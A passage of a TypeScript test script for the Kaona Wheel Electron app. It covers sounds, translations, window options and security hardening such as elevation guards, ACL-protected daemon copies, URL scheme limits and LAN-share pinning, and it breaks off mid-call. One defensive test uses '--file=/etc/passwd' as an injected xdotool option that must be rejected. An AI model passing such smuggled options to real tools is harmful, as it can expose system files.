    logPass("Kaona Kit 1.2.0, pill (onglets, Réglages, profils, mini-outils), toggle (Réglages), themeRipple (8 thèmes), confirm (export/import), cascade + highlight (recherches), dissolve + undoBar (macro, profil) ; roue à 0 ms ; 15 langues ; 0 U+2713 / ⚡");
  }

  // Kaona Kit 1.3.0, interface sounds set type by type.
  {
    const comp = (f: string) => fs.readFileSync(path.join(root, "src", "components", f), "utf8");
    const soundsSrc = comp("KaonaSoundSettings.tsx");
    const overlay = comp("RadialOverlayWindow.tsx");
    const macroTab = comp("MacroStudioTab.tsx");
    const hapticsSrc = fs.readFileSync(path.join(root, "src", "core", "haptics.ts"), "utf8");
    const bridgeSrc = fs.readFileSync(path.join(root, "src", "core", "kaonaKit.ts"), "utf8");

    // The kit's own filter, for real: kaona-sons.js 1.1.0 run in a sandbox with a fake localStorage.
    const vm = await import("node:vm");
    const store = new Map<string, string>();
    const sandbox: Record<string, unknown> = {
      localStorage: { getItem: (k: string) => (store.has(k) ? store.get(k)! : null), setItem: (k: string, v: string) => store.set(k, String(v)), removeItem: (k: string) => store.delete(k) },
      addEventListener: () => {},
      dispatchEvent: () => true,
    };
    sandbox.globalThis = sandbox;
    vm.createContext(sandbox);
    vm.runInContext(fs.readFileSync(path.join(root, "vendor", "kaona-kit", "1.3.0", "kaona-sons.js"), "utf8"), sandbox);
    const S = sandbox.KaonaSons as {
      version: string;
      groupes: () => Array<{ id: string; sons: string[] }>;
      couperGroupe: (id: string, c?: boolean) => boolean;
      groupeCoupe: (id: string) => boolean;
      groupeDe: (id: string) => string | null;
      couper: (c?: boolean) => boolean;
    };
    assert.equal(S.version, "1.1.0");
    // (Arrays from the sandbox realm: compared as text.)
    assert.equal(S.groupes().map((g) => g.id).join(","), "hover,click,toggles,notify,feedback,windows", "Les six types, dans l'ordre de la fiche 35");
    assert.equal(S.groupeDe("hover"), "hover", "Le son du secteur (hover) est du type « Hover »");
    for (const [son, type] of [["click", "click"], ["toggle-on", "toggles"], ["toggle-off", "toggles"], ["error", "feedback"], ["done", "feedback"], ["open", "windows"], ["close", "windows"]]) {
      assert.equal(S.groupeDe(son), type, `${son} : type ${type}`);
    }
    S.couperGroupe("hover", true);
    assert.equal(store.get("kaona:sons:off"), '["hover"]', "Type coupé rangé dans kaona:sons:off (la clé de Flow)");
    assert.ok(S.groupeCoupe("hover") && !S.groupeCoupe("click"), "Couper « Hover » laisse « Clicks »");
    S.couper(true);
    assert.equal(store.get("kaona:sons"), "off");
    S.couper(false);
    assert.ok(S.groupeCoupe("hover"), "Tout rallumer : les types retrouvent leur état d'avant");

    // Settings: the kit's ready-made block, the six types (a desktop app with a mouse), 15 languages.
    assert.ok(soundsSrc.includes("sons.reglages(host") && soundsSrc.includes("groupes: KAONA_SOUND_GROUPS") && soundsSrc.includes("block?.destroy()"), "Réglages : KaonaSons.reglages, les six types, retiré au démontage");
    assert.ok(bridgeSrc.includes('export const KAONA_SOUND_GROUPS: KaonaSoundGroup[] = ["hover", "click", "toggles", "notify", "feedback", "windows"]'), "Types de sons de la fiche 35");
    const FICHE_35: Record<string, string> = {
      "settings.sounds.title": "Interface sounds",
      "settings.sounds.desc": "Short sounds for clicks, switches, notifications and windows.",
      "settings.sounds.types": "Sound types",
      "settings.sounds.group.hover": "Hover (mouse over)",
      "settings.sounds.group.click": "Clicks",
      "settings.sounds.group.toggles": "Switches on / off",
      "settings.sounds.group.notify": "Notifications and messages",
      "settings.sounds.group.feedback": "Done, copy, cancel, error",
      "settings.sounds.group.windows": "Windows, drops, capture",
    };
    for (const [k, en] of Object.entries(FICHE_35)) {
      assert.equal(t("en", k as Parameters<typeof t>[1]), en, `${k} : texte anglais de la fiche 35`);
      for (const loc of SUPPORTED_LOCALES) {
        const v = t(loc, k as Parameters<typeof t>[1]);
        assert.ok(v && v !== k, `${k} traduit (${loc})`);
        if (loc !== "en" && k !== "settings.sounds.group.click") assert.notEqual(v, en, `${k} traduit en ${loc}`);
      }
    }
    assert.equal(t("fr", "settings.sounds.title"), "Sons d'interface");
    for (const loc of SUPPORTED_LOCALES) assert.ok(tp(loc, "macro.recordAdded") !== "macro.recordAdded", `macro.recordAdded traduit (${loc})`);

    // Sounds: all through KaonaSons.jouer (the kit filters by type), no filter of the app's own.
    const walk = (d: string): string[] => fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(path.join(d, e.name)) : [path.join(d, e.name)]));
    for (const f of walk(path.join(root, "src")).filter((f) => /\.tsx?$/.test(f))) {
      const src = fs.readFileSync(f, "utf8");
      assert.ok(!/KaonaSons\.jouer\s*=|__groupFilter|new Audio\(|AudioContext\(/.test(src), `${path.relative(root, f)} : aucun filtre maison ni son hors du kit`);
    }
    // The hover sound is the pointer passing over a sector or blooming a ring, never a key.
    assert.ok(/public sliceTick[\s\S]{0,120}playKaonaSound\("hover"\)/.test(hapticsSrc) && /public panel\(open: boolean\)[\s\S]{0,120}"open" : "close"/.test(hapticsSrc), "Roue : hover au passage d'un secteur ; open / close pour une sous-roue ou la recherche");
    const keyHandler = overlay.slice(overlay.indexOf('wheelBridge.onEvent<{ key: string }>("overlay:wheelKey"'), overlay.indexOf('if (key === "OmniSearch")'));
    assert.ok(keyHandler.length > 100 && !/sliceTick|pushPastBloom/.test(keyHandler), "Roue : aucune touche ne joue le son de survol");
    const fnBody = (name: string) => overlay.slice(overlay.indexOf(`const ${name} = useCallback(`), overlay.indexOf("[", overlay.indexOf("}", overlay.indexOf(`const ${name} = useCallback(`) + 40) + 1));
    for (const fn of ["popSubWheel", "toggleWheelEditMode", "openOmniSearch"]) {
      assert.ok(!/sliceTick|pushPastBloom/.test(fnBody(fn)), `Roue : ${fn} (aussi au clavier) ne joue pas le son de survol`);
    }
    assert.ok(overlay.includes("No sound on a thumb-wheel volume step"), "Molette du pouce sur le volume : aucun son");

    // Map of gestures: Macro Studio recording confirms once its steps are saved.
    assert.ok(macroTab.includes('confirmWork(recordBtnRef.current, () => recordedSteps, { doneLabel: tp(effLocale, "macro.recordAdded") })') && macroTab.includes("ref={recordBtnRef}"), "Enregistreur de macros : confirm (s2·h3) une fois les étapes enregistrées");

    // The app's own looping animations stop under the four guardrails too.
    const appCss = fs.readFileSync(path.join(root, "src", "index.css"), "utf8");
    assert.ok(['html.kaona-calm :is(.animate-pulse, .animate-spin)', 'html.kaona-lite :is(.animate-pulse, .animate-spin)', 'html[data-perf="low"] :is(.animate-pulse, .animate-spin)'].every((s) => appCss.includes(s)) && /prefers-reduced-motion: reduce\)\s*\{\s*\.animate-pulse,\s*\.animate-spin\s*\{\s*animation: none !important;/.test(appCss), "Garde-fous : animate-pulse et animate-spin coupés");
    logPass("Kaona Kit 1.3.0, « Interface sounds » + 6 types (KaonaSons.reglages, kaona:sons:off), hover au passage d'un secteur seulement, aucun filtre maison, confirm de l'enregistreur de macros, 15 langues");
  }

  // 4n. Mode Administrateur (dossier,
  // démon, détection, liens, chemins système), xdotool, partage LAN, Cloud Sync.
  {
    const eg = require("../electron/elevation-guard.cjs");
    const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8").replace(/\r\n/g, "\n");
    const engineSrc = fs.readFileSync(path.join(root, "electron", "integrations-engine.cjs"), "utf8").replace(/\r\n/g, "\n");
    const fnSlice = (src: string, start: string, end: string) => {
      const i = src.indexOf(start);
      assert.ok(i >= 0, `Introuvable : ${start}`);
      return src.slice(i, src.indexOf(end, i + start.length));
    };

    // ── un slice « dossier » n'ouvre qu'un dossier, sans arguments ──
    const launchFn = fnSlice(mainSrc, "async function launchTarget(", "\nlet jsMacroAbort");
    assert.ok(launchFn.includes("if ((await fs.promises.stat(target)).isDirectory()) folderPath = target;"), "dossier vérifié sur le disque, sans bloquer la roue");
    assert.ok(
      launchFn.includes("ensureSensitiveApproved(sensitive && effectiveKind !== kind ? { ...sensitive, kind: effectiveKind } : sensitive)") &&
        launchFn.indexOf("ensureSensitiveApproved(") < launchFn.indexOf("if (folderPath) {"),
      "approbation avant l'ouverture, même empreinte (type déclaré), libellé du type réel"
    );
    assert.ok(launchFn.includes('const effectiveKind = kind === "folder" && !folderPath ? "app" : kind;'), "un « dossier » qui n'en est pas un est traité comme une appli");
    assert.ok(
      launchFn.indexOf('.includes(effectiveKind) && (await refuseLaunchWhenElevated())') > 0 &&
        launchFn.indexOf('.includes(effectiveKind) && (await refuseLaunchWhenElevated())') < launchFn.indexOf("if (folderPath) {"),
      "garde Administrateur appliquée au type réel, avant toute ouverture"
    );
    assert.ok(launchFn.includes('kind !== "folder" && action.args'), "arguments ignorés pour un dossier");
    assert.ok(!/includes\(kind\) && \(await refuseLaunchWhenElevated\(\)\)/.test(launchFn), "plus de garde sur le type déclaré");

    // ── détection élevée fail-closed, un échec n'est pas gardé ──
    const probeFn = fnSlice(mainSrc, "function probeProcessElevation()", "\n}\n");
    assert.ok(probeFn.includes('.catch(() => "unknown")') && !probeFn.includes("liveState.isAdmin"), "whoami en échec = inconnu, jamais « standard »");
    assert.ok(/\.then\(\(\{ stdout \}\) => \{\s*processElevation = /.test(probeFn) && !/\.catch\([^)]*\)\s*=>\s*\{[^}]*processElevation =/.test(probeFn), "seul un résultat lu est gardé pour la session");
    assert.ok(/function isProcessElevated\(\) \{\s*return probeProcessElevation\(\)\s*\.then\(\(state\) => state !== "standard"\)\s*\.catch\(\(\) => true\);/.test(mainSrc), "élévation inconnue = élevé (garde de lancement)");
    assert.ok(mainSrc.includes('path.join(windowsSystem32(), "whoami.exe")') && /\/\[\\\\\/\]ntdll\\\.dll\$\/i/.test(mainSrc), "System32 lu là où ntdll.dll est chargé, pas dans %SystemRoot%");
    assert.ok(!/process\.env\.SystemRoot/.test(mainSrc), "Plus aucun chemin système tiré de %SystemRoot%");

    // ── copie du démon dans un dossier réservé aux Administrateurs ──
    {
      const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "kw-admin-copy-"));
      try {
        const pf = path.join(tmp, "Program Files");
        fs.mkdirSync(pf);
        const src = path.join(tmp, "install", "wheel-hook.exe");
        fs.mkdirSync(path.dirname(src));
        fs.writeFileSync(src, Buffer.from("MZ daemon v1"));
        fs.writeFileSync(path.join(path.dirname(src), "wheel-hook.exe.config"), "<configuration/>");
        const calls: string[][] = [];
        const ok = await eg.prepareElevatedDaemonCopy({ sourceExe: src, programFilesDir: pf, runIcacls: async (a: string[]) => (calls.push(a), true), randomName: () => "r1" });
        assert.equal(ok.ok, true, "Copie préparée");
        assert.equal(ok.exePath, path.join(pf, eg.ADMIN_DAEMON_DIR_NAME, "r1", "wheel-hook.exe"), "Copie sous Program Files, même nom (clé du manifeste)");
        assert.deepEqual(fs.readdirSync(ok.dir), ["wheel-hook.exe"], "Le démon seul : ni .exe.config ni DLL voisine");
        assert.equal(eg.sha256File(ok.exePath), eg.sha256File(src));
        const flat = calls.map((a) => a.join(" "));
        for (const d of [path.join(pf, eg.ADMIN_DAEMON_DIR_NAME), ok.dir]) {
          assert.ok(flat.includes(`${d} /setowner *S-1-5-32-544 /q`), "Propriétaire : Administrateurs (par SID)");
          assert.ok(flat.includes(`${d} /inheritance:r /grant:r *S-1-5-32-544:(OI)(CI)F *S-1-5-18:(OI)(CI)F *S-1-5-32-545:(OI)(CI)RX /q`), "Écriture : Administrateurs et SYSTEM seulement, par SID");
        }
        assert.ok(calls.length === 4, "Droits posés avant la copie, sur les deux dossiers");
        const again = await eg.prepareElevatedDaemonCopy({ sourceExe: src, programFilesDir: pf, runIcacls: async () => true, randomName: () => "r1" });
        assert.deepEqual(again, { ok: false, reason: "copy_failed" }, "Dossier déjà présent : refusé (création non récursive)");
        const denied = await eg.prepareElevatedDaemonCopy({ sourceExe: src, programFilesDir: pf, runIcacls: async () => false, randomName: () => "r2" });
        assert.deepEqual(denied, { ok: false, reason: "acl_failed" }, "Droits non posés : refus");
        assert.ok(!fs.existsSync(path.join(pf, eg.ADMIN_DAEMON_DIR_NAME, "r2")), "Dossier sans droits supprimé");
        const throwsEperm = { ...fs, mkdirSync: () => { const e: any = new Error("denied"); e.code = "EPERM"; throw e; } };
        assert.deepEqual(await eg.prepareElevatedDaemonCopy({ sourceExe: src, programFilesDir: pf, runIcacls: async () => true, fs: throwsEperm }), { ok: false, reason: "not_admin" }, "Program Files refusé : processus non élevé");
        assert.deepEqual(await eg.prepareElevatedDaemonCopy({ sourceExe: src, programFilesDir: path.join(tmp, "absent"), runIcacls: async () => true }), { ok: false, reason: "copy_failed" });
        fs.mkdirSync(path.join(pf, eg.ADMIN_DAEMON_DIR_NAME, "vieux"));
        eg.sweepElevatedDaemonCopies({ programFilesDir: pf, keep: ok.dir });
        assert.deepEqual(fs.readdirSync(path.join(pf, eg.ADMIN_DAEMON_DIR_NAME)), ["r1"], "Copies des sessions précédentes supprimées, la courante gardée");
      } finally {
        fs.rmSync(tmp, { recursive: true, force: true });
      }
      const resolveFn = fnSlice(mainSrc, "async function resolveDaemonToStart(", "\n}\n");
      assert.ok(resolveFn.includes("exePath: elevatedDaemonCopy.exePath,") && resolveFn.includes("return { spec: { ...daemonSpec, bin: elevatedDaemonCopy.exePath } };"), "l'empreinte est vérifiée sur le fichier réellement lancé (la copie)");
      assert.ok(resolveFn.indexOf("prepareElevatedDaemonCopy(") < resolveFn.indexOf("verifyDaemonIntegrity("), "Copie avant le contrôle d'empreinte");
      assert.ok(resolveFn.includes('if (copy.reason === "not_admin" && state === "unknown") return { spec: daemonSpec };'), "Élévation inconnue : seul un refus de Program Files prouve le mode standard");
      assert.ok(resolveFn.includes('path.join(windowsSystem32(), "icacls.exe")') && mainSrc.includes('path.join(windowsSystem32(), "reg.exe")'), "icacls et reg par chemin complet");
      const hookCs = fs.readFileSync(path.join(root, "native", "wheel-hook.cs"), "utf8").replace(/\r\n/g, "\n");
      assert.ok(hookCs.includes("[assembly: DefaultDllImportSearchPaths(DllImportSearchPath.System32)]"), "DLL P/Invoke chargées depuis System32 seulement");
      // no launch step in the daemon's macro player.
      assert.ok(!hookCs.includes('case "launch":'), "plus d'étape « launch » dans le démon");
      // packaged, only the daemon shipped with this app.
      const resolveCmd = fnSlice(mainSrc, "function resolveNativeDaemonCommand()", 'if (process.platform === "darwin")');
      assert.ok(!resolveCmd.includes('"Programs"') && resolveCmd.includes('...(app.isPackaged ? [] : [path.join(ROOT_DIR, "native", "wheel-hook.exe")])'), "pas de démon pris dans une autre installation");
    }

    // ── programmes système par chemin complet ──
    for (const [name, src] of [["main.cjs", mainSrc], ["integrations-engine.cjs", engineSrc]] as const) {
      assert.ok(!/spawn\(\s*"(?:powershell\.exe|cmd\.exe|sndvol\.exe|SndVol\.exe|osascript)"/.test(src), `aucun programme système lancé par son nom seul (${name})`);
    }
    assert.ok(/\.catch\(async \(\) => \{\s*if \(await refuseLaunchWhenElevated\(\)\) return;\s*try \{\s*spawn\(path\.join\(windowsSystem32\(\), "SndVol\.exe"\)/.test(mainSrc), "SndVol derrière la garde Administrateur");

    // ── en mode élevé, liens http, https et mailto seulement ──
    assert.ok(mainSrc.includes('const ELEVATED_URL_SCHEMES = new Set(["http:", "https:", "mailto:"]);'), "liste fermée de schémas");
    assert.ok(launchFn.indexOf("if (!ELEVATED_URL_SCHEMES.has(scheme) && (await isProcessElevated())) {") > 0 && launchFn.indexOf("ELEVATED_URL_SCHEMES.has(scheme)") < launchFn.indexOf("await shell.openExternal(target);"), "schéma vérifié avant l'ouverture");

    // ── xdotool, texte et touches jamais lus comme des options ──
    const linuxSrc = fs.readFileSync(path.join(root, "native", "wheel-hook-linux.py"), "utf8").replace(/\r\n/g, "\n");
    assert.ok(!/\["xdotool", "(?:type|key|keydown|keyup)"(?!(?:, "--clearmodifiers")?, "--",)/.test(linuxSrc), "« -- » avant le texte ou la touche");
    assert.ok(!/\["xdotool", sub, (?!"--",)/.test(linuxSrc), "keydown / keyup avec « -- »");
    assert.equal((linuxSrc.match(/\["xdotool", (?:"type", "--clearmodifiers"|"key", "--clearmodifiers"|sub), "--",/g) || []).length, 4, "les 4 appels (2 type, key, keydown/keyup) corrigés");
    const pyCheck = [
      "import ast, sys",
      "src = open(sys.argv[1], encoding='utf8').read()",
      "fn = next(n for n in ast.parse(src).body if isinstance(n, ast.FunctionDef) and n.name == 'safe_xdo_key')",
      "ns = {}",
      "exec(compile(ast.Module(body=[fn], type_ignores=[]), 'k', 'exec'), ns)",
      "k = ns['safe_xdo_key']",
      "assert k('-') == 'minus' and k('a') == 'a' and k('F5') == 'F5' and k(' ') == 'space'",
      "assert k('--file=/etc/passwd') is None and k('-x') is None and k('a b') is None and k('') is None",
      "print('ok')",
    ].join("\n");
    assert.equal(execFileSync("python", ["-I", "-c", pyCheck, path.join(root, "native", "wheel-hook-linux.py")], { encoding: "utf8" }).trim(), "ok", "touche « - » = minus, toute autre option refusée");

    // ── partage LAN, fichier épinglé et durée bornée ──
    {
      const { createLanShareService, LAN_SHARE_MAX_DOWNLOAD_MS } = require("../electron/lan-share.cjs");
      assert.equal(LAN_SHARE_MAX_DOWNLOAD_MS, 10 * 60 * 1000);
      const lanSrc = fs.readFileSync(path.join(root, "electron", "lan-share.cjs"), "utf8").replace(/\r\n/g, "\n");
      assert.ok(lanSrc.includes("setTimeout(() => res.destroy(), LAN_SHARE_MAX_DOWNLOAD_MS)") && lanSrc.includes("clearTimeout(deadline);"), "téléchargement coupé au bout de 10 min");
      assert.ok(lanSrc.includes("fs.createReadStream(null, { fd: opened.fd, autoClose: true })") && lanSrc.includes("st.dev !== entry.dev || st.ino !== entry.ino"), "flux ouvert depuis le descripteur vérifié");
      const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "kw-lan-pin-"));
      const file = path.join(tmpDir, "a.txt");
      fs.writeFileSync(file, "original");
      const svc = createLanShareService({ getLocalLanIp: () => "127.0.0.2", openOverlayTool: () => {}, broadcast: () => {}, msgLocale: (fr: string) => fr });
      try {
        const started = await svc.startEphemeralLanFileShare(file);
        assert.equal(started.ok, true);
        const head = await fetch(started.url, { method: "HEAD" });
        assert.equal(head.status, 200);
        assert.equal(head.headers.get("content-length"), "8");
        fs.rmSync(file);
        fs.writeFileSync(file, "remplacé par un autre fichier");
        const swapped = await fetch(started.url);
        assert.equal(swapped.status, 410, "fichier remplacé depuis le partage : refusé");
        await swapped.text();
      } finally {
        svc.close();
        await new Promise((r) => setTimeout(r, 20));
        fs.rmSync(tmpDir, { recursive: true, force: true });
      }
    }

    // ── Cloud Sync, réponse et nombre de profils bornés ──
    {
      const sync = require("../electron/kaona-sync.cjs");
      const guard = require("../electron/config-guard.cjs");
      assert.equal(sync.MAX_RESPONSE_BYTES, 2 * 1024 * 1024);
      assert.equal(await sync.readResponseTextCapped(new Response("{\"ok\":true}")), "{\"ok\":true}");
      await assert.rejects(sync.readResponseTextCapped(new Response("x".repeat(3 * 1024 * 1024))), /trop volumineuse/, "réponse de 3 Mo refusée");
      await assert.rejects(sync.readResponseTextCapped(new Response("x", { headers: { "content-length": String(3 * 1024 * 1024) } })), /trop volumineuse/, "taille annoncée trop grande refusée");
      assert.equal(guard.MAX_PROFILES, 64);

      const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "kw-sync-cap-"));
      const userData = path.join(tmp, "Kaona Wheel");
      fs.mkdirSync(userData, { recursive: true });
      fs.writeFileSync(path.join(userData, "kaona-session.json"), JSON.stringify({ token: "tok_wheel_own_session_0123456789", user: { id: "u1" }, expiresAt: new Date(Date.now() + 86400000).toISOString() }));
      fs.writeFileSync(path.join(userData, "kaona-sync-meta.json"), JSON.stringify({ consentAt: new Date().toISOString() }));
      const values: Record<string, unknown> = {};
      for (let i = 0; i < 70; i += 1) values[`wheel.p.remote${i}`] = { at: Date.now() + 1000, v: { id: `remote_${i}`, name: `P${i}`, ring1: [], ring2: [] } };
      let localConfig: any = { settings: {}, profiles: [{ id: "global", name: "Global", ring1: [], ring2: [], isDefault: true }], macros: [], snippets: [] };
      let merged: any = null;
      const realFetch = globalThis.fetch;
      const realSetInterval = globalThis.setInterval;
      const intervals: ReturnType<typeof setInterval>[] = [];
      // @ts-expect-error test double: fake Kaona ID API
      globalThis.fetch = async (url: string, init: { method?: string } = {}) =>
        new Response(JSON.stringify(String(url).endsWith("/v1/me/settings") && (init.method || "GET") === "GET" ? { values } : { ok: true }), { status: 200, headers: { "Content-Type": "application/json" } });
      // @ts-expect-error test double
      globalThis.setInterval = (...args: Parameters<typeof setInterval>) => { const id = realSetInterval(...args); intervals.push(id); return id; };
      try {
        const cloud = sync.createKaonaCloudSync({
          app: { getPath: (k: string) => (k === "userData" ? userData : tmp) },
          getConfig: () => localConfig,
          applyMergedConfig: (m: any) => { merged = m; localConfig = m; },
          onStateChanged: () => {},
          safeStorage: { isEncryptionAvailable: () => false },
        });
        await cloud.init();
        assert.equal((await cloud.syncNow("manual")).ok, true);
      } finally {
        globalThis.fetch = realFetch;
        globalThis.setInterval = realSetInterval;
        for (const id of intervals) clearInterval(id);
        fs.rmSync(tmp, { recursive: true, force: true });
      }
      assert.ok(merged, "Profils distants fusionnés");
      assert.equal(merged.profiles.length, 64, "64 profils au plus, le 65e distant ignoré");
    }
    logPass("Dossier = dossier, démon copié en dossier protégé (3 échecs max), élévation fail-closed, liens et chemins système bornés, xdotool « -- », partage LAN épinglé, Cloud Sync borné");
  }

  // 4y. Mission Control, Dock, trigger capture, administrator preview, 15 languages.
  {
    const opts = require("../electron/window-options.cjs");
    const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    const studioSrc = fs.readFileSync(path.join(root, "src", "components", "StudioDashboard.tsx"), "utf8");
    const onboardingSrc = fs.readFileSync(path.join(root, "src", "components", "OnboardingModal.tsx"), "utf8");
    const css = ["index.css", "studio-shell.css", "studio-light.css", "studio-round.css"].map((f) => fs.readFileSync(path.join(root, "src", f), "utf8")).join("\n");

    // 1. No ghost window in Mission Control: helper windows flagged, flag applied again
    //    after every setVisibleOnAllWorkspaces(), and hidden with hide(), never opacity.
    const hiddenCalls: boolean[] = [];
    const fakeWin = { isDestroyed: () => false, setHiddenInMissionControl: (h: boolean) => hiddenCalls.push(h) };
    assert.equal(opts.keepOutOfMissionControl(fakeWin, "darwin"), true);
    assert.equal(opts.keepOutOfMissionControl(fakeWin, "win32"), false);
    assert.equal(opts.keepOutOfMissionControl({ isDestroyed: () => true, setHiddenInMissionControl: () => hiddenCalls.push(false) }, "darwin"), false);
    assert.deepEqual(hiddenCalls, [true]);
    assert.equal(opts.shelfWindowOptions({ x: 0, y: 0, width: 1, height: 1 }, "/p.cjs").hiddenInMissionControl, true, "Étagère absente de Mission Control");
    assert.equal(opts.overlayWindowOptions({ x: 0, y: 0, width: 1, height: 1 }, "/p.cjs").hiddenInMissionControl, true);
    const workspaceCalls = mainSrc.split(".setVisibleOnAllWorkspaces(").length - 1;
    const keepCalls = mainSrc.split("windowOptions.keepOutOfMissionControl(").length - 1;
    assert.ok(workspaceCalls >= 3 && keepCalls === workspaceCalls, "Mission Control : drapeau réappliqué après chaque setVisibleOnAllWorkspaces");
    assert.ok(!/\.setOpacity\(/.test(mainSrc), "Aucune fenêtre cachée par opacité");

    // 2. One set of window buttons on macOS: frameless Studio, no traffic lights, no settings button.
    const studioMac = opts.studioWindowOptions({ platform: "darwin", iconPath: "i.png", preloadPath: "/p.cjs" });
    assert.ok(studioMac.frame === false && studioMac.titleBarStyle === undefined && studioMac.trafficLightPosition === undefined);
    assert.ok(!css.includes("k-winbtn--settings") && !css.includes("k-winbtn--bug"), "CSS des anciens boutons Paramètres / bug retiré");
    assert.ok(css.includes(`--k-bg: ${opts.STUDIO_BACKGROUND};`), "Fond de la fenêtre Studio = --k-bg du thème par défaut");
    assert.ok(studioSrc.includes("k-winbtn--update") && /appInfo\?\.upToDate === false && !isStoreBuild && \(\s*<button/.test(studioSrc), "Icône Mise à jour disponible à côté de Réduire");
    assert.ok(studioSrc.includes('src="./kaona-wheel-icon.png"') && !studioSrc.includes('src="./orb-soft.png"'), "Logo Kaona Wheel dans l'en-tête de la barre latérale");
    assert.ok(css.includes("--kg-side-w, 256px"), "Barre latérale assez large (libellés des 15 langues)");

    // Rounded Studio on Windows: transparent window drawn by the page, resize handles in the page, square macOS.
    const studioWin32 = opts.studioWindowOptions({ platform: "win32", iconPath: "i.ico", preloadPath: "/p.cjs" });
    assert.ok(studioWin32.transparent === true && studioWin32.backgroundColor === "#00000000" && studioWin32.hasShadow === false, "Studio Windows transparent");
    assert.ok(!studioMac.transparent, "Studio macOS inchangé (déjà arrondi par le système)");
    assert.ok(css.includes('html[data-round="1"] .kaona-shell') && css.includes(".k-rz--se"), "Fenêtre arrondie et poignées de redimensionnement");
    const winIpcSrc = fs.readFileSync(path.join(root, "electron", "ipc", "window-ipc.cjs"), "utf8");
    assert.ok(winIpcSrc.includes("(n|s|e|w|ne|nw|se|sw)") && winIpcSrc.includes("getMinimumSize"), "Redimensionnement : bords acceptés et taille minimale");

    // Finishes: smart scrollbars on every platform, shortcuts in the app font and one cap per key.
    assert.ok(css.includes(".is-scrolling::-webkit-scrollbar-thumb") && !css.includes('html[data-platform="darwin"] ::-webkit-scrollbar-thumb'), "Barres de défilement intelligentes sur toutes les plateformes");
    assert.ok(/kbd\s*\{\s*font-family: var\(--k-font\)/.test(css), "Raccourcis dans la police de l'appli");
    assert.ok(studioSrc.includes("<KeyCaps keys={triggerKeys}"), "Chaque touche du raccourci dans sa touche");

    assert.ok(studioSrc.includes("usePanelWidth(\"kaona:sidebarWidth\"") && studioSrc.includes("usePanelWidth(\"kaona:detailsWidth\"") && css.includes(".kg-grip--insp"), "Barre latérale et panneau de détails redimensionnables");

    assert.ok(fs.existsSync(path.join(root, "src", "aura-g.css")) && fs.readFileSync(path.join(root, "src", "index.css"), "utf8").includes("aura-g.css") && studioSrc.includes("k-liquid k-liquid--accent kg-cta"), "Boutons Aura chargés et utilisés dans le Studio");

    {
      const acc = fs.readFileSync(path.join(root, "src", "core", "accentColor.ts"), "utf8");
      const cfgGuard = fs.readFileSync(path.join(root, "electron", "config-guard.cjs"), "utf8");
      const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
      assert.ok(DEFAULT_CONFIG.settings.livingCover === false, "Fond animé éteint par défaut");
      assert.ok(mainSrc.includes("livingCoverReset") && cfgGuard.includes("accentColor"), "Fond animé remis à zéro une fois, accent filtré");
      assert.ok(acc.includes("--kg-tint") && studioSrc.includes("applyAccentColor") && studioSrc.includes("data-accent-id"), "Couleur d'accent indépendante du thème");
      assert.ok(!studioSrc.includes('locale === "fr"'), "Aucun libellé fr/en écrit en dur dans le Studio : tout passe par les 15 langues");
      assert.ok(studioSrc.includes("FloatPortal") && css.includes(".kg-float") && /blur\(24px\) saturate\(1\.4\)/.test(css), "Fenêtres flottantes en verre dépoli, rendues sous body");
      assert.ok(!/\.k-seg[^{]*\{[^}]*overflow-x\s*:\s*auto/.test(css) && css.includes("[data-wrapped]") && studioSrc.includes("panelSpare"), "Sélecteurs à bulle sans défilement horizontal (retour à la ligne), panneaux latéraux bornés pour garder la colonne centrale");
      assert.ok(css.includes(".kg-state") && !/rounded-full[^"]*bg-(?:emerald|amber|rose)-500/.test(studioSrc), "États en point de 6 px et mot, plus de pastilles à bord et fond");
      assert.ok(!/inset 0 -1\.5px 0/.test(css), "Aucun bouton souligné dans le CSS du Studio");
    }

    // 3. Dock / taskbar of a minimized Studio.
    const { createDockVisibility } = require("../electron/dock-visibility.cjs");
    let dockSettings: { hideDockWhenMinimized: boolean } = { hideDockWhenMinimized: false };
    const dockLog: string[] = [];
    const fakeApp = { dock: { hide: () => dockLog.push("dock.hide"), show: () => { dockLog.push("dock.show"); return Promise.resolve(); } } };
    const studioWin = {
      hide: () => dockLog.push("win.hide"),
      setSkipTaskbar: (v: boolean) => dockLog.push(`skip:${v}`),
      isDestroyed: () => false,
      isMinimized: () => true,
    };
    const macDock = createDockVisibility({ platform: "darwin", app: fakeApp, getSettings: () => dockSettings });
    macDock.onStudioGone();
    assert.equal(macDock.minimizeStudio(studioWin), false, "Réglage coupé : réduction normale");
    assert.deepEqual(dockLog, [], "Réglage coupé par défaut : le Dock ne bouge pas");
    dockSettings = { hideDockWhenMinimized: true };
    assert.equal(macDock.minimizeStudio(studioWin), true);
    macDock.onStudioGone();
    assert.deepEqual(dockLog, ["win.hide", "dock.hide"], "macOS : fenêtre cachée, Dock masqué une seule fois");
    macDock.onStudioShown(studioWin);
    assert.deepEqual(dockLog.slice(-1), ["dock.show"]);
    const winDock = createDockVisibility({ platform: "win32", app: {}, getSettings: () => dockSettings });
    dockLog.length = 0;
    assert.equal(winDock.minimizeStudio(studioWin), false, "Windows : la fenêtre se réduit");
    winDock.onStudioMinimized(studioWin);
    winDock.onStudioShown(studioWin);
    dockSettings = { hideDockWhenMinimized: false };
    winDock.onSettingChanged({ studioWin, studioVisible: true });
    assert.deepEqual(dockLog, ["skip:true", "skip:false", "skip:false"], "Windows : skipTaskbar le temps de la réduction");
    const defaults = require("../electron/default-config.cjs").DEFAULT_CONFIG.settings;
    assert.ok(defaults.launchAtStartup === false && defaults.hideDockWhenMinimized === false, "Lancer au démarrage et Masquer du Dock décochés par défaut");

    // 4. Trigger capture: clear answer when the hook is missing, restart after a grant, time limit.
    const { createTriggerCapture } = require("../electron/trigger-capture.cjs");
    const sent: string[] = [];
    let pendingTimer: (() => void) | null = null;
    let ended: unknown = null;
    const fakeTimers = {
      setTimeout: (fn: () => void) => { pendingTimer = fn; return 1; },
      clearTimeout: () => { pendingTimer = null; },
    };
    let hooks: { mouseHook: boolean; keyboardHook: boolean } = { mouseHook: false, keyboardHook: false };
    let trusted = false;
    let restarts = 0;
    const capture = createTriggerCapture({
      platform: "darwin",
